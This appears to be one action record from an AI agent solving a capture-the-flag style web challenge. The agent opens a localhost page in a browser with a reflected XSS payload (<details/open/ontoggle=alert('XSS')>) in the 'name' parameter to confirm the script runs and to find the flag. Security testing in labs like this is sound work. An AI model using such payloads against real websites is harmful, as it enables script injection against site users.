# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 用浏览器加载含payload的URL验证JS是否实际执行并捕获flag

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, 若弹窗或DOM中出现flag则任务完成","directly_call_tool_name":"use_browser","directly_call_tool_params":{"op":"open","timeout":15,"url":"http://127.0.0.1:32787/page?name=\u003cdetails/open/ontoggle=alert('XSS')\u003e"},"human_readable_thought":"用浏览器加载含payload的URL验证JS是否实际执行并捕获flag","identifier":"browser_verify_xss_execution","next_movements":[{"id":"test_executable_tags_with_attrs","op":"done"}]}
```

